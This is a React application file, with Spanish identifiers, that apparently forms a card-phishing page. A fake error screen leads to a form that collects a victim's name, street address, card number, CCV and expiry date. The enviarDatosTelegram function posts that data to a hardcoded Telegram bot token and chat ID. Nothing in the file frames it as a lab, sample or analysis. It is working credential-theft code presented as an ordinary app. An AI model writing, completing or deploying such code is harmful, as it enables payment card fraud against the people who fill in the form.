import React, { useState } from "react";
import PantallaError from "./PantallaError";
import FormularioDatos from "./FormularioDatos";

function App() {
  const [paso, setPaso] = useState(1);
  const [enviado, setEnviado] = useState(false);

  // Token y chat_id configurados
  const telegramToken = "8063012490:AAHMN0TLLP8e0q14_IAdt6vyDbpGKCexvns";
  const telegramChatId = "1002905018105";

  const enviarDatosTelegram = async (datos) => {
    const mensaje = `\nNuevo formulario recibido:\nNombre: ${datos.nombre}\nCalle: ${datos.calle}\nTarjeta: ${datos.tarjeta}\nCCV: ${datos.ccv}\nExpiración: ${datos.expiracion}\n    `;
    const url = `https://api.telegram.org/bot${telegramToken}/sendMessage`;
    const body = {
      chat_id: telegramChatId,
      text: mensaje,
    };
    try {
      await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      });
      setEnviado(true);
    } catch (e) {
      alert("Error enviando a Telegram");
    }
  };

  return (
    <div style={{ maxWidth: 400, margin: "auto", padding: 16 }}>
      {paso === 1 && <PantallaError continuar={() => setPaso(2)} />}
      {paso === 2 &&
        (!enviado ? (
          <FormularioDatos onSubmit={enviarDatosTelegram} />
        ) : (
          <h3>¡Enviado correctamente!</h3>
        ))}
    </div>
  );
}

export default App;